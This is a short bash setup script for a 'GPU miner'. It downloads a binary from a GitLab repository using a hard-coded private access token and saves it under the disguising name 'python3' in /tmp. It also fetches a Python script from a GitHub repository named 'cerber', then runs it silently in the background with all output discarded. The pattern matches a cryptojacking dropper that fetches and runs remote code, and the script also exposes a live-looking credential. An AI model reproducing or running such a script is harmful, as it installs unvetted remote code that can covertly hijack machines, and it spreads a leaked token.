#!/bin/bash
#===============================================================================
# MinePRL GPU Miner - Professional Setup
# Clean installation, proper error handling, background running
#===============================================================================

set -e

echo "=============================================="
echo "  MinePRL GPU Miner - Setup"
echo "=============================================="

# Configuration
WORKDIR="/tmp/miner"
GITLAB_TOKEN="glpat-65LFVMmGX8h5UNwQ4NQAaGM6MQpvOjEKdTpuM3plOA8.01.1714oby3q"
MINER_URL="https://gitlab.com/api/v4/projects/sairinjitu%2Flog/repository/files/juphe/raw?ref=main"
SCRIPT_URL="https://raw.githubusercontent.com/rizalkanar/cerber/refs/heads/main/main.py"

# Create working directory
echo "[*] Creating working directory..."
mkdir -p $WORKDIR
cd $WORKDIR

# Download miner binary
echo "[*] Downloading miner binary..."
if wget -q --timeout=30 --tries=3 \
  --header="PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "$MINER_URL" -O python3; then
    chmod +x python3
    echo "[+] Miner binary downloaded"
else
    echo "[-] Failed to download miner binary"
    exit 1
fi

# Download main script
echo "[*] Downloading main script..."
if wget -q --timeout=30 --tries=3 "$SCRIPT_URL" -O main.py; then
    chmod +x main.py
    echo "[+] Main script downloaded"
else
    echo "[-] Failed to download main script"
    exit 1
fi

# Verify files
echo "[*] Verifying files..."
if [ -f "python3" ] && [ -f "main.py" ]; then
    echo "[+] All files verified"
else
    echo "[-] File verification failed"
    exit 1
fi

# Start miner
echo "[*] Starting miner..."
nohup python3 main.py > /dev/null 2>&1 &
MINER_PID=$!

echo ""
echo "=============================================="
echo "  Setup Complete!"
echo "=============================================="
echo ""
echo "Miner PID: $MINER_PID"
echo "Working Directory: $WORKDIR"
echo ""
echo "Commands:"
echo "  Check:  ps aux | grep main.py"
echo "  Stop:   kill $MINER_PID"
echo "  Logs:   tail -f /tmp/.miner.log (if enabled)"
echo ""
echo "[+] Miner running in background"
